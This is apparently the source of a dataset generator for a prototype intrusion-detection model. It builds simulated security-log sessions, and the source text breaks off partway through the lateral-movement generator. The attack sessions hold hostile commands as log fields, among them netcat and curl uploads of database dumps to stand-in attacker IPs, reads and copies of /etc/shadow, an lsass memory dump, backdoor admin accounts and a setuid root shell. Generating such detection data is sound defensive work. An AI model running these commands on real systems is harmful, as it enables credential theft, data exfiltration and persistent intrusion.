"""
CyberGuard AI — Phase 3 Realistic Simulated SIEM Event-Stream Dataset Generator.

Generates multi-session raw security events across five categories:
    - Normal
    - Brute Force
    - Data Exfiltration
    - Privilege Escalation
    - Lateral Movement

Every session is sorted chronologically and processed sequentially through the
canonical V2 feature extractor (`extract_features`) so training, validation,
testing, and future live inference share the exact same feature pipeline.

NOTE: This is a simulated SIEM telemetry dataset for academic research and
prototype evaluation; it does not represent genuine enterprise production logs.
"""

import json
import os
import random
from datetime import datetime, timedelta, timezone
from typing import Any, Dict, List, Tuple

import numpy as np
import pandas as pd

from backend.app.ml.feature_engineering import (
    FEATURE_COLUMNS_V2,
    FEATURE_SCHEMA_VERSION,
    extract_features,
)

DATASETS_DIR = os.path.join(
    os.path.dirname(os.path.dirname(os.path.dirname(__file__))), "datasets"
)
V2_FEATURES_CSV = os.path.join(DATASETS_DIR, "security_events_v2_features.csv")
V2_RAW_JSONL = os.path.join(DATASETS_DIR, "security_events_v2_raw.jsonl")

DEFAULT_SEED = 42
CLASSES = [
    "Normal",
    "Brute Force",
    "Data Exfiltration",
    "Privilege Escalation",
    "Lateral Movement",
]

NORMAL_USERS = [
    "sarah_m",
    "david_k",
    "alice_w",
    "raj_p",
    "emma_t",
    "liam_c",
    "maya_n",
    "noah_b",
    "olivia_s",
    "ethan_r",
    "priya_v",
    "lucas_g",
]
ADMIN_USERS = ["ops_admin", "sec_ops", "dba_mike", "infra_lead"]
SVC_ACCOUNTS = ["backup_service", "ci_runner", "monitoring_svc", "etl_worker"]

WORKSTATIONS = [f"workstation-{i:02d}" for i in range(1, 16)]
DEV_HOSTS = [f"dev-box-{i:02d}" for i in range(1, 7)]
SERVERS = ["app-server-01", "app-server-02", "server-02", "server-db01", "auth-gateway-01", "backup-node-01", "dc-primary"]

INTERNAL_WS_IPS = [f"10.0.1.{i}" for i in range(15, 65)] + [f"192.168.10.{i}" for i in range(10, 40)]
INTERNAL_DEV_IPS = [f"172.20.5.{i}" for i in range(10, 35)]
INTERNAL_SRV_IPS = [f"10.0.4.{i}" for i in range(10, 35)] + ["10.0.5.20", "172.16.2.15"]

EXTERNAL_LEGIT_IPS = ["52.216.10.5", "104.16.132.229", "151.101.1.69", "8.8.8.8", "34.117.59.81", "2001:4860:4860::8888"]
EXTERNAL_ATTACKER_IPS = [
    "198.51.100.12",
    "198.51.100.42",
    "198.51.100.77",
    "203.0.113.88",
    "203.0.113.105",
    "192.0.2.55",
    "45.155.205.91",
    "185.220.101.34",
    "2001:db8:dead::42",
]


def _iso(dt: datetime) -> str:
    return dt.astimezone(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def _pick_session_start(rng: random.Random, base_day: datetime, allow_offhours_prob: float) -> datetime:
    day_offset = rng.randint(0, 29)
    if rng.random() < allow_offhours_prob:
        hour = rng.choice([0, 1, 2, 3, 4, 5, 22, 23])
    else:
        hour = rng.randint(7, 20)
    minute = rng.randint(0, 59)
    second = rng.randint(0, 59)
    return base_day + timedelta(days=day_offset, hours=hour, minutes=minute, seconds=second)


def _generate_normal_session(
    rng: random.Random,
    np_rng: np.random.Generator,
    session_id: str,
    base_day: datetime,
) -> List[Dict[str, Any]]:
    pattern = rng.choices(
        ["standard_workday", "dev_admin", "backup_sync", "typo_login", "multi_host_ops", "db_analyst"],
        weights=[0.46, 0.16, 0.12, 0.10, 0.08, 0.08],
        k=1,
    )[0]

    start_ts = _pick_session_start(
        rng, base_day, allow_offhours_prob=0.35 if pattern == "backup_sync" else 0.08
    )
    events: List[Dict[str, Any]] = []

    if pattern == "standard_workday":
        user = rng.choice(NORMAL_USERS)
        device = rng.choice(WORKSTATIONS)
        src_ip = rng.choice(INTERNAL_WS_IPS)
        n_events = rng.randint(6, 16)
        cur_t = start_ts
        # Initial login
        events.append({
            "session_id": session_id,
            "timestamp": _iso(cur_t),
            "source_ip": src_ip,
            "destination_ip": rng.choice(INTERNAL_SRV_IPS),
            "username": user,
            "device": device,
            "event_type": "Successful Login",
            "status": "Success",
            "severity": "Low",
            "port": rng.choice([443, 445, 22]),
            "protocol": "TCP",
            "bytes_transferred": int(np_rng.integers(1200, 8000)),
            "failed_attempts_count": 0,
            "command": None,
            "process_name": "explorer.exe",
            "label": "Normal",
        })
        for _ in range(n_events - 1):
            cur_t += timedelta(seconds=rng.randint(15, 240))
            kind = rng.choice(["dns", "web", "file", "api"])
            if kind == "dns":
                events.append({
                    "session_id": session_id,
                    "timestamp": _iso(cur_t),
                    "source_ip": src_ip,
                    "destination_ip": "10.0.1.1",
                    "username": user,
                    "device": device,
                    "event_type": "DNS Query",
                    "status": "Success",
                    "severity": "Info",
                    "port": 53,
                    "protocol": "UDP",
                    "bytes_transferred": int(np_rng.integers(128, 1024)),
                    "failed_attempts_count": 0,
                    "command": None,
                    "process_name": "dns-client.exe",
                    "label": "Normal",
                })
            elif kind == "web":
                events.append({
                    "session_id": session_id,
                    "timestamp": _iso(cur_t),
                    "source_ip": src_ip,
                    "destination_ip": rng.choice(EXTERNAL_LEGIT_IPS),
                    "username": user,
                    "device": device,
                    "event_type": "HTTPS Request",
                    "status": "Success",
                    "severity": "Info",
                    "port": 443,
                    "protocol": "TCP",
                    "bytes_transferred": int(np_rng.lognormal(mean=8.5, sigma=1.4)),
                    "failed_attempts_count": 0,
                    "command": None,
                    "process_name": "chrome.exe",
                    "label": "Normal",
                })
            elif kind == "file":
                events.append({
                    "session_id": session_id,
                    "timestamp": _iso(cur_t),
                    "source_ip": src_ip,
                    "destination_ip": rng.choice(INTERNAL_SRV_IPS[:3]),
                    "username": user,
                    "device": device,
                    "event_type": "File Access",
                    "status": "Success",
                    "severity": "Low",
                    "port": 445,
                    "protocol": "TCP",
                    "bytes_transferred": int(np_rng.lognormal(mean=10.0, sigma=1.5)),
                    "failed_attempts_count": 0,
                    "command": None,
                    "process_name": "smbclient",
                    "label": "Normal",
                })
            else:
                events.append({
                    "session_id": session_id,
                    "timestamp": _iso(cur_t),
                    "source_ip": src_ip,
                    "destination_ip": rng.choice(INTERNAL_SRV_IPS[:2]),
                    "username": user,
                    "device": device,
                    "event_type": "API Call",
                    "status": "Success",
                    "severity": "Info",
                    "port": rng.choice([443, 8080]),
                    "protocol": "TCP",
                    "bytes_transferred": int(np_rng.integers(500, 65000)),
                    "failed_attempts_count": 0,
                    "command": None,
                    "process_name": "curl",
                    "label": "Normal",
                })

    elif pattern == "dev_admin":
        user = rng.choice(ADMIN_USERS + NORMAL_USERS[:4])
        device = rng.choice(DEV_HOSTS + SERVERS[:2])
        src_ip = rng.choice(INTERNAL_DEV_IPS)
        n_events = rng.randint(6, 12)
        cur_t = start_ts
        benign_admin_cmds = [
            ("sudo systemctl status nginx", "sudo"),
            ("sudo apt-get update", "sudo"),
            ("chmod 644 /var/www/html/index.html", "chmod"),
            ("git pull origin main", "git"),
            ("docker ps -a", "docker"),
            ("systemctl restart app-worker", "systemctl"),
        ]
        for i in range(n_events):
            cur_t += timedelta(seconds=rng.randint(20, 180))
            if i == 0:
                events.append({
                    "session_id": session_id,
                    "timestamp": _iso(cur_t),
                    "source_ip": src_ip,
                    "destination_ip": rng.choice(INTERNAL_SRV_IPS[:3]),
                    "username": user,
                    "device": device,
                    "event_type": "Successful Login",
                    "status": "Success",
                    "severity": "Low",
                    "port": 22,
                    "protocol": "TCP",
                    "bytes_transferred": int(np_rng.integers(2000, 6000)),
                    "failed_attempts_count": 0,
                    "command": None,
                    "process_name": "sshd",
                    "label": "Normal",
                })
            else:
                # 35% of dev_admin steps include routine sudo/system management
                use_admin = rng.random() < 0.35
                cmd, proc = rng.choice(benign_admin_cmds) if use_admin else ("ls -la /opt/app", "bash")
                events.append({
                    "session_id": session_id,
                    "timestamp": _iso(cur_t),
                    "source_ip": src_ip,
                    "destination_ip": src_ip,
                    "username": user,
                    "device": device,
                    "event_type": "Process Execution",
                    "status": "Success",
                    "severity": "Low",
                    "port": 0,
                    "protocol": "LOCAL",
                    "bytes_transferred": int(np_rng.integers(512, 32000)),
                    "failed_attempts_count": 0,
                    "command": cmd,
                    "process_name": proc,
                    "label": "Normal",
                })

    elif pattern == "backup_sync":
        user = rng.choice(SVC_ACCOUNTS)
        device = rng.choice(["backup-node-01", "app-server-01", "server-db01"])
        src_ip = rng.choice(INTERNAL_SRV_IPS)
        is_cloud_backup = rng.random() < 0.40
        dst_ip = rng.choice(EXTERNAL_LEGIT_IPS[:3]) if is_cloud_backup else "10.0.5.20"
        n_events = rng.randint(5, 10)
        cur_t = start_ts
        for i in range(n_events):
            cur_t += timedelta(seconds=rng.randint(30, 240))
            xfer = int(np_rng.uniform(250_000, 65_000_000)) if i >= n_events - 3 else int(np_rng.integers(4096, 120_000))
            events.append({
                "session_id": session_id,
                "timestamp": _iso(cur_t),
                "source_ip": src_ip,
                "destination_ip": dst_ip,
                "username": user,
                "device": device,
                "event_type": "File Synchronization",
                "status": "Success",
                "severity": "Info",
                "port": 443 if is_cloud_backup else 22,
                "protocol": "TCP",
                "bytes_transferred": xfer,
                "failed_attempts_count": 0,
                "command": "/usr/bin/rsync -avz /var/log /backup/" if not is_cloud_backup else "aws s3 sync /var/backups s3://corp-backup",
                "process_name": "rsync" if not is_cloud_backup else "aws",
                "label": "Normal",
            })

    elif pattern == "typo_login":
        user = rng.choice(NORMAL_USERS)
        device = rng.choice(WORKSTATIONS)
        src_ip = rng.choice(INTERNAL_WS_IPS)
        dst_ip = "10.0.4.15"
        n_fails = rng.randint(1, 3)
        cur_t = start_ts
        for f_idx in range(n_fails):
            cur_t += timedelta(seconds=rng.randint(10, 45))
            events.append({
                "session_id": session_id,
                "timestamp": _iso(cur_t),
                "source_ip": src_ip,
                "destination_ip": dst_ip,
                "username": user,
                "device": "auth-gateway-01",
                "event_type": "Failed Login",
                "status": "Failure",
                "severity": "Low",
                "port": rng.choice([22, 443]),
                "protocol": "TCP",
                "bytes_transferred": int(np_rng.integers(800, 1800)),
                "failed_attempts_count": f_idx + 1,
                "command": None,
                "process_name": "sshd",
                "label": "Normal",
            })
        cur_t += timedelta(seconds=rng.randint(8, 30))
        events.append({
            "session_id": session_id,
            "timestamp": _iso(cur_t),
            "source_ip": src_ip,
            "destination_ip": dst_ip,
            "username": user,
            "device": device,
            "event_type": "Successful Login",
            "status": "Success",
            "severity": "Low",
            "port": 443,
            "protocol": "TCP",
            "bytes_transferred": int(np_rng.integers(2000, 5500)),
            "failed_attempts_count": 0,
            "command": None,
            "process_name": "sshd",
            "label": "Normal",
        })
        for _ in range(rng.randint(3, 6)):
            cur_t += timedelta(seconds=rng.randint(20, 120))
            events.append({
                "session_id": session_id,
                "timestamp": _iso(cur_t),
                "source_ip": src_ip,
                "destination_ip": rng.choice(INTERNAL_SRV_IPS),
                "username": user,
                "device": device,
                "event_type": "HTTPS Request",
                "status": "Success",
                "severity": "Info",
                "port": 443,
                "protocol": "TCP",
                "bytes_transferred": int(np_rng.integers(1000, 40000)),
                "failed_attempts_count": 0,
                "command": None,
                "process_name": "chrome.exe",
                "label": "Normal",
            })

    elif pattern == "multi_host_ops":
        user = rng.choice(ADMIN_USERS + SVC_ACCOUNTS[:2])
        device = rng.choice(DEV_HOSTS)
        src_ip = rng.choice(INTERNAL_DEV_IPS)
        targets = rng.sample(INTERNAL_SRV_IPS, k=rng.randint(3, 5))
        cur_t = start_ts
        for t_ip in targets:
            for _ in range(rng.randint(1, 2)):
                cur_t += timedelta(seconds=rng.randint(15, 120))
                events.append({
                    "session_id": session_id,
                    "timestamp": _iso(cur_t),
                    "source_ip": src_ip,
                    "destination_ip": t_ip,
                    "username": user,
                    "device": device,
                    "event_type": "Health Check",
                    "status": "Success",
                    "severity": "Info",
                    "port": rng.choice([22, 443, 8080, 5432]),
                    "protocol": "TCP",
                    "bytes_transferred": int(np_rng.integers(500, 20000)),
                    "failed_attempts_count": 0,
                    "command": "curl -s http://internal/health",
                    "process_name": "ansible",
                    "label": "Normal",
                })

    else:  # db_analyst
        user = rng.choice(["dba_mike", "sarah_m", "raj_p"])
        device = rng.choice(DEV_HOSTS + WORKSTATIONS[:4])
        src_ip = rng.choice(INTERNAL_DEV_IPS)
        cur_t = start_ts
        benign_queries = [
            "SELECT count(*) FROM order_metrics WHERE day >= CURRENT_DATE - 7;",
            "SELECT id, status FROM job_queue LIMIT 50;",
            "EXPLAIN ANALYZE SELECT region, sum(total) FROM sales_summary GROUP BY region;",
        ]
        for _ in range(rng.randint(5, 10)):
            cur_t += timedelta(seconds=rng.randint(20, 150))
            events.append({
                "session_id": session_id,
                "timestamp": _iso(cur_t),
                "source_ip": src_ip,
                "destination_ip": "10.0.4.20",
                "username": user,
                "device": device,
                "event_type": "Database Query",
                "status": "Success",
                "severity": "Info",
                "port": 5432,
                "protocol": "TCP",
                "bytes_transferred": int(np_rng.integers(2048, 450_000)),
                "failed_attempts_count": 0,
                "command": rng.choice(benign_queries),
                "process_name": "psql",
                "label": "Normal",
            })

    return events


def _generate_brute_force_session(
    rng: random.Random,
    np_rng: np.random.Generator,
    session_id: str,
    base_day: datetime,
) -> List[Dict[str, Any]]:
    pattern = rng.choices(
        ["ssh_rapid_spray", "slow_password_spray", "web_brute", "brute_with_breach"],
        weights=[0.35, 0.25, 0.20, 0.20],
        k=1,
    )[0]
    start_ts = _pick_session_start(rng, base_day, allow_offhours_prob=0.55)
    user = rng.choice(NORMAL_USERS[:6] + ADMIN_USERS)
    dst_ip = rng.choice(["10.0.4.15", "10.0.4.12", "10.0.4.18"])
    device = rng.choice(["auth-gateway-01", "endpoint-03", "app-server-01"])
    events: List[Dict[str, Any]] = []
    cur_t = start_ts

    if pattern == "ssh_rapid_spray":
        src_ip = rng.choice(EXTERNAL_ATTACKER_IPS)
        n_attempts = rng.randint(8, 22)
        for i in range(n_attempts):
            cur_t += timedelta(seconds=rng.randint(2, 12))
            events.append({
                "session_id": session_id,
                "timestamp": _iso(cur_t),
                "source_ip": src_ip,
                "destination_ip": dst_ip,
                "username": user,
                "device": device,
                "event_type": "Failed Login",
                "status": "Failure",
                "severity": "High" if i >= 4 else "Medium",
                "port": 22,
                "protocol": "TCP",
                "bytes_transferred": int(np_rng.integers(900, 2200)),
                "failed_attempts_count": i + 1,
                "command": None,
                "process_name": "sshd",
                "label": "Brute Force",
            })

    elif pattern == "slow_password_spray":
        src_ips = rng.sample(EXTERNAL_ATTACKER_IPS, k=rng.randint(1, 3))
        n_attempts = rng.randint(5, 11)
        for i in range(n_attempts):
            cur_t += timedelta(seconds=rng.randint(45, 140))
            events.append({
                "session_id": session_id,
                "timestamp": _iso(cur_t),
                "source_ip": rng.choice(src_ips),
                "destination_ip": dst_ip,
                "username": user,
                "device": device,
                "event_type": "Authentication Failure",
                "status": "Failure",
                "severity": "Medium",
                "port": rng.choice([22, 3389]),
                "protocol": "TCP",
                "bytes_transferred": int(np_rng.integers(1000, 3000)),
                "failed_attempts_count": i + 1,
                "command": None,
                "process_name": "sshd",
                "label": "Brute Force",
            })

    elif pattern == "web_brute":
        src_ip = rng.choice(EXTERNAL_ATTACKER_IPS)
        n_attempts = rng.randint(7, 16)
        for i in range(n_attempts):
            cur_t += timedelta(seconds=rng.randint(3, 20))
            events.append({
                "session_id": session_id,
                "timestamp": _iso(cur_t),
                "source_ip": src_ip,
                "destination_ip": dst_ip,
                "username": user,
                "device": "app-server-01",
                "event_type": "Failed Login",
                "status": "Failure",
                "severity": "Medium" if i < 6 else "High",
                "port": rng.choice([443, 8080]),
                "protocol": "TCP",
                "bytes_transferred": int(np_rng.integers(600, 3500)),
                "failed_attempts_count": i + 1,
                "command": None,
                "process_name": "nginx",
                "label": "Brute Force",
            })

    else:  # brute_with_breach
        src_ip = rng.choice(EXTERNAL_ATTACKER_IPS)
        n_fails = rng.randint(5, 14)
        for i in range(n_fails):
            cur_t += timedelta(seconds=rng.randint(4, 25))
            events.append({
                "session_id": session_id,
                "timestamp": _iso(cur_t),
                "source_ip": src_ip,
                "destination_ip": dst_ip,
                "username": user,
                "device": device,
                "event_type": "Failed Login",
                "status": "Failure",
                "severity": "High" if i >= 3 else "Medium",
                "port": rng.choice([22, 3389]),
                "protocol": "TCP",
                "bytes_transferred": int(np_rng.integers(1000, 2000)),
                "failed_attempts_count": i + 1,
                "command": None,
                "process_name": "sshd",
                "label": "Brute Force",
            })
        cur_t += timedelta(seconds=rng.randint(5, 20))
        events.append({
            "session_id": session_id,
            "timestamp": _iso(cur_t),
            "source_ip": src_ip,
            "destination_ip": dst_ip,
            "username": user,
            "device": device,
            "event_type": "Successful Login",
            "status": "Success",
            "severity": "High",
            "port": 22,
            "protocol": "TCP",
            "bytes_transferred": int(np_rng.integers(3200, 6000)),
            "failed_attempts_count": 0,
            "command": None,
            "process_name": "sshd",
            "label": "Brute Force",
        })

    return events


def _generate_exfiltration_session(
    rng: random.Random,
    np_rng: np.random.Generator,
    session_id: str,
    base_day: datetime,
) -> List[Dict[str, Any]]:
    pattern = rng.choices(
        ["c2_large_dump", "low_slow_chunked", "db_stage_and_upload", "https_stealth_exfil"],
        weights=[0.30, 0.25, 0.25, 0.20],
        k=1,
    )[0]
    start_ts = _pick_session_start(rng, base_day, allow_offhours_prob=0.65)
    user = rng.choice(NORMAL_USERS[:5] + ["dba_mike", "ops_admin"])
    device = rng.choice(["endpoint-03", "server-db01", "server-02", "workstation-07"])
    src_ip = rng.choice(INTERNAL_SRV_IPS[:4] + INTERNAL_WS_IPS[:10])
    ext_ip = rng.choice(EXTERNAL_ATTACKER_IPS)
    events: List[Dict[str, Any]] = []
    cur_t = start_ts

    # Optional preceding normal baseline inside session so bytes_out_ratio spikes authentically
    for _ in range(rng.randint(2, 4)):
        cur_t += timedelta(seconds=rng.randint(20, 90))
        events.append({
            "session_id": session_id,
            "timestamp": _iso(cur_t),
            "source_ip": src_ip,
            "destination_ip": "10.0.4.20",
            "username": user,
            "device": device,
            "event_type": "File Access",
            "status": "Success",
            "severity": "Low",
            "port": 445,
            "protocol": "TCP",
            "bytes_transferred": int(np_rng.integers(2048, 16384)),
            "failed_attempts_count": 0,
            "command": None,
            "process_name": "bash",
            "label": "Data Exfiltration",
        })

    if pattern == "c2_large_dump":
        for _ in range(rng.randint(3, 6)):
            cur_t += timedelta(seconds=rng.randint(15, 90))
            events.append({
                "session_id": session_id,
                "timestamp": _iso(cur_t),
                "source_ip": src_ip,
                "destination_ip": ext_ip,
                "username": user,
                "device": device,
                "event_type": "High-Volume Data Transfer",
                "status": "Success",
                "severity": "Critical",
                "port": rng.choice([4444, 8888, 31337, 443]),
                "protocol": "TCP",
                "bytes_transferred": int(np_rng.uniform(15_000_000, 140_000_000)),
                "failed_attempts_count": 0,
                "command": f"nc -w 3 {ext_ip} 4444 < backup_dump.sql.gz",
                "process_name": "nc",
                "label": "Data Exfiltration",
            })

    elif pattern == "low_slow_chunked":
        # Intentionally moderate transfer volumes (200KB - 4MB) to avoid trivial byte-cutoff shortcuts
        for idx in range(rng.randint(5, 9)):
            cur_t += timedelta(seconds=rng.randint(30, 150))
            events.append({
                "session_id": session_id,
                "timestamp": _iso(cur_t),
                "source_ip": src_ip,
                "destination_ip": ext_ip,
                "username": user,
                "device": device,
                "event_type": "Outbound Transfer",
                "status": "Success",
                "severity": "High",
                "port": rng.choice([443, 8080, 8888]),
                "protocol": "TCP",
                "bytes_transferred": int(np_rng.uniform(220_000, 3_800_000)),
                "failed_attempts_count": 0,
                "command": f"curl -X POST https://{ext_ip}/ingest -d @part_{idx}.tar.gz",
                "process_name": "curl",
                "label": "Data Exfiltration",
            })

    elif pattern == "db_stage_and_upload":
        cur_t += timedelta(seconds=rng.randint(15, 60))
        events.append({
            "session_id": session_id,
            "timestamp": _iso(cur_t),
            "source_ip": src_ip,
            "destination_ip": "10.0.4.20",
            "username": user,
            "device": "server-02",
            "event_type": "Sensitive Access",
            "status": "Success",
            "severity": "Critical",
            "port": 5432,
            "protocol": "TCP",
            "bytes_transferred": int(np_rng.uniform(400_000, 2_500_000)),
            "failed_attempts_count": 0,
            "command": "psql -d production_vault -c 'SELECT * FROM customer_vault_records;'",
            "process_name": "psql",
            "label": "Data Exfiltration",
        })
        for _ in range(rng.randint(3, 5)):
            cur_t += timedelta(seconds=rng.randint(20, 75))
            events.append({
                "session_id": session_id,
                "timestamp": _iso(cur_t),
                "source_ip": src_ip,
                "destination_ip": ext_ip,
                "username": user,
                "device": device,
                "event_type": "Large Data Transfer",
                "status": "Success",
                "severity": "Critical",
                "port": rng.choice([443, 4444]),
                "protocol": "TCP",
                "bytes_transferred": int(np_rng.uniform(4_000_000, 90_000_000)),
                "failed_attempts_count": 0,
                "command": f"curl -F file=@vault_dump.tar.gz https://{ext_ip}:4444/upload",
                "process_name": "curl",
                "label": "Data Exfiltration",
            })

    else:  # https_stealth_exfil
        cur_t += timedelta(seconds=rng.randint(20, 60))
        events.append({
            "session_id": session_id,
            "timestamp": _iso(cur_t),
            "source_ip": src_ip,
            "destination_ip": src_ip,
            "username": user,
            "device": device,
            "event_type": "Sensitive Access",
            "status": "Success",
            "severity": "High",
            "port": 5432,
            "protocol": "TCP",
            "bytes_transferred": int(np_rng.integers(50_000, 300_000)),
            "failed_attempts_count": 0,
            "command": "pg_dump customer_records > /tmp/export.sql",
            "process_name": "pg_dump",
            "label": "Data Exfiltration",
        })
        for _ in range(rng.randint(3, 6)):
            cur_t += timedelta(seconds=rng.randint(25, 110))
            events.append({
                "session_id": session_id,
                "timestamp": _iso(cur_t),
                "source_ip": src_ip,
                "destination_ip": rng.choice(EXTERNAL_LEGIT_IPS[:2] + EXTERNAL_ATTACKER_IPS[:3]),
                "username": user,
                "device": device,
                "event_type": "HTTPS Request",
                "status": "Success",
                "severity": "High",
                "port": 443,
                "protocol": "TCP",
                "bytes_transferred": int(np_rng.uniform(800_000, 12_000_000)),
                "failed_attempts_count": 0,
                "command": "python3 exfil_chunk.py /tmp/export.sql",
                "process_name": "python3",
                "label": "Data Exfiltration",
            })

    return events


def _generate_privilege_escalation_session(
    rng: random.Random,
    np_rng: np.random.Generator,
    session_id: str,
    base_day: datetime,
) -> List[Dict[str, Any]]:
    pattern = rng.choices(
        ["sudo_shadow_abuse", "hidden_account_create", "windows_ps_token", "setuid_probe"],
        weights=[0.30, 0.25, 0.25, 0.20],
        k=1,
    )[0]
    start_ts = _pick_session_start(rng, base_day, allow_offhours_prob=0.60)
    user = rng.choice(NORMAL_USERS[:8])
    device = rng.choice(DEV_HOSTS + ["endpoint-03", "endpoint-07", "app-server-02"])
    src_ip = rng.choice(INTERNAL_DEV_IPS + INTERNAL_WS_IPS[:8])
    events: List[Dict[str, Any]] = []
    cur_t = start_ts

    # Optional initial auth step
    if rng.random() < 0.50:
        events.append({
            "session_id": session_id,
            "timestamp": _iso(cur_t),
            "source_ip": src_ip,
            "destination_ip": src_ip,
            "username": user,
            "device": device,
            "event_type": "Successful Login",
            "status": "Success",
            "severity": "Medium",
            "port": 22,
            "protocol": "TCP",
            "bytes_transferred": int(np_rng.integers(1500, 4500)),
            "failed_attempts_count": 0,
            "command": None,
            "process_name": "sshd",
            "label": "Privilege Escalation",
        })

    if pattern == "sudo_shadow_abuse":
        cmds = [
            ("sudo cat /etc/shadow && whoami /priv", "sudo", "Privileged Activity"),
            ("sudo /bin/bash -c 'chmod 777 /etc/sudoers.d/custom'", "sudo", "Privileged Activity"),
            ("su - root -c 'cat /etc/shadow'", "su", "Privilege Escalation"),
            ("sudo cp /etc/shadow /tmp/.cache", "sudo", "Sensitive Access"),
        ]
        for _ in range(rng.randint(4, 8)):
            cur_t += timedelta(seconds=rng.randint(15, 95))
            cmd, proc, etype = rng.choice(cmds)
            events.append({
                "session_id": session_id,
                "timestamp": _iso(cur_t),
                "source_ip": src_ip,
                "destination_ip": src_ip,
                "username": user,
                "device": device,
                "event_type": etype,
                "status": "Success",
                "severity": "High",
                "port": 0,
                "protocol": "LOCAL",
                "bytes_transferred": int(np_rng.integers(500, 28000)),
                "failed_attempts_count": 0,
                "command": cmd,
                "process_name": proc,
                "label": "Privilege Escalation",
            })

    elif pattern == "hidden_account_create":
        cmds = [
            ("useradd -m -s /bin/bash hidden_admin", "useradd", "Security Account Modification"),
            ("usermod -aG sudo hidden_admin", "usermod", "Security Account Modification"),
            ("visudo -f /etc/sudoers.d/backdoor", "visudo", "Privileged Activity"),
            ("passwd -u hidden_admin", "passwd", "Security Account Modification"),
        ]
        for _ in range(rng.randint(4, 7)):
            cur_t += timedelta(seconds=rng.randint(20, 110))
            cmd, proc, etype = rng.choice(cmds)
            events.append({
                "session_id": session_id,
                "timestamp": _iso(cur_t),
                "source_ip": src_ip,
                "destination_ip": src_ip,
                "username": user,
                "device": device,
                "event_type": etype,
                "status": "Success",
                "severity": "High",
                "port": 0,
                "protocol": "LOCAL",
                "bytes_transferred": int(np_rng.integers(256, 8000)),
                "failed_attempts_count": 0,
                "command": cmd,
                "process_name": proc,
                "label": "Privilege Escalation",
            })

    elif pattern == "windows_ps_token":
        cmds = [
            ("powershell.exe -NoP -NonI -enc JABjAGwAaQBlAG4AdAA=", "powershell.exe", "Privileged Activity"),
            ("whoami /priv", "whoami.exe", "Privilege Escalation"),
            ("net localgroup administrators dev_user02 /add", "net.exe", "Security Account Modification"),
            ("reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run /v sys", "reg.exe", "Privileged Activity"),
            ("procdump -ma lsass.exe C:\\temp\\lsass.dmp", "procdump.exe", "Credential Dumping"),
        ]
        for _ in range(rng.randint(4, 8)):
            cur_t += timedelta(seconds=rng.randint(10, 90))
            cmd, proc, etype = rng.choice(cmds)
            events.append({
                "session_id": session_id,
                "timestamp": _iso(cur_t),
                "source_ip": src_ip,
                "destination_ip": src_ip,
                "username": user,
                "device": device,
                "event_type": etype,
                "status": "Success",
                "severity": "Critical" if "lsass" in cmd else "High",
                "port": 0,
                "protocol": "LOCAL",
                "bytes_transferred": int(np_rng.integers(1024, 95000)),
                "failed_attempts_count": 0,
                "command": cmd,
                "process_name": proc,
                "label": "Privilege Escalation",
            })

    else:  # setuid_probe
        cmds = [
            ("chmod +s /tmp/rootbash", "chmod", "Privileged Activity"),
            ("chown root /tmp/rootbash", "chown", "Privileged Activity"),
            ("sudo -l", "sudo", "Privileged Activity"),
            ("chmod 777 /etc/passwd", "chmod", "Privilege Escalation"),
        ]
        for _ in range(rng.randint(4, 6)):
            cur_t += timedelta(seconds=rng.randint(15, 80))
            cmd, proc, etype = rng.choice(cmds)
            events.append({
                "session_id": session_id,
                "timestamp": _iso(cur_t),
                "source_ip": src_ip,
                "destination_ip": src_ip,
                "username": user,
                "device": device,
                "event_type": etype,
                "status": "Success" if rng.random() > 0.2 else "Failure",
                "severity": "High",
                "port": 0,
                "protocol": "LOCAL",
                "bytes_transferred": int(np_rng.integers(0, 12000)),
                "failed_attempts_count": 0,
                "command": cmd,
                "process_name": proc,
                "label": "Privilege Escalation",
            })

    return events


def _generate_lateral_movement_session(
    rng: random.Random,
    np_rng: np.random.Generator,
    session_id: str,
    base_day: datetime,
) -> List[Dict[str, Any]]:
    pattern = rng.choices(
        ["smb_rdp_fanout", "ssh_pivot_chain", "stealth_lateral_hops"],
        weights=[0.40, 0.35, 0.25],
        k=1,
    )[0]
    start_ts = _pick_session_start(rng, base_day, allow_offhours_prob=0.55)
    user = rng.choice(NORMAL_USERS[:6] + ADMIN_USERS[:2])
    pivot_src = rng.choice(INTERNAL_WS_IPS[:12] + INTERNAL_DEV_IPS[:6])
    device = rng.choice(WORKSTATIONS[:6] + ["endpoint-03", "dev-box-02"])
    events: List[Dict[str, Any]] = []
    cur_t = start_ts

    if pattern == "smb_rdp_fanout":
        targets = rng.sample(INTERNAL_SRV_IPS + INTERNAL_WS_IPS[:6], k=rng.randint(4, 8))
        for t_ip in targets:
            for step in range(rng.randint(1, 2)):
                cur_t += timedelta(seconds=rng.randint(10, 75))
                port = rng.choice([445, 3389, 135])
                fail = step == 0 and rng.random() < 0.35
                events.append({
                    "session_id": session_id,
                    "timestamp": _iso(cur_t),
                    "source_ip": pivot_src,
                    "destination_ip": t_ip,
                    "username": user,
                    "device": device,
                    "event_type": "Failed Login" if fail else rng.choice(["SMB Connection", "Remote Logon", "Lateral Movement"]),
                    "status": "Failure" if fail else "Success",
                    "severity": "High",
                    "port": port,
                    "protocol": "TCP",
                    "bytes_transferred": int(np_rng.uniform(4000, 350_000)),
                    "failed_attempts_count": 1 if fail else 0,
                    "command": "psexec \\\\" + t_ip + " cmd.exe" if port == 445 and not fail else None,
                    "process_name": "psexec.exe" if port == 445 else "mstsc.exe",
                    "label": "Lateral Movement",
                })

    elif pattern == "ssh_pivot_chain":
        hop_ips = [pivot_src] + rng.sample(INTERNAL_SRV_IPS, k=rng.randint(3, 5))
        for idx in range(len(hop_ips) - 1):
            cur_t += timedelta(seconds=rng.randint(15, 90))
            events.append({
                "session_id": session_id,
                "timestamp": _iso(cur_t),
                "source_ip": hop_ips[idx],
                "destination_ip": hop_ips[idx + 1],
                "username": user,
                "device": rng.choice(SERVERS[:4]),
                "event_type": "SSH Lateral Connection",
                "status": "Success",
                "severity": "High",
                "port": 22,
                "protocol": "TCP",
                "bytes_transferred": int(np_rng.uniform(8000, 280_000)),
                "failed_attempts_count": 0,
                "command": f"ssh -o StrictHostKeyChecking=no {user}@{hop_ips[idx + 1]}",
                "process_name": "ssh",
                "label": "Lateral Movement",
            })
            # Follow-up enumeration on jumped host
            cur_t += timedelta(seconds=rng.randint(10, 45))
            events.append({
                "session_id": session_id,
                "timestamp": _iso(cur_t),
                "source_ip": hop_ips[idx],
                "destination_ip": hop_ips[idx + 1],
                "username": user,
                "device": rng.choice(SERVERS[:4]),
                "event_type": "Remote Discovery",
                "status": "Success",
                "severity": "Medium",
